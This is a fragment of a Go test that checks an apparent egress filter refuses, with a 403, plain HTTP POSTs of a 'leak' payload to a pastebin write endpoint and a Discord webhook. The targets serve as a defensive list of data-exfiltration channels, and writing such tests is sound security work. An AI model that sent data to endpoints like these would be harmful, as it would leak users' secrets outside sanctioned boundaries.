	// Plain HTTP POST to pastebin.com write endpoint and discord webhook must be refused 403.
	for _, target := range []string{
		"http://pastebin.com/api/api_post.php",
		"http://discord.com/api/webhooks/12345/secret",
	} {
		respPost, err := hc.Post(target, "application/json", strings.NewReader(`{"data":"leak"}`))
		if err != nil {
			t.Fatalf("POST %s: %v", target, err)
		}
		_ = respPost.Body.Close()
		if respPost.StatusCode != http.StatusForbidden {
			t.Fatalf("POST %s status = %d, want 403", target, respPost.StatusCode)
		}
	}
}
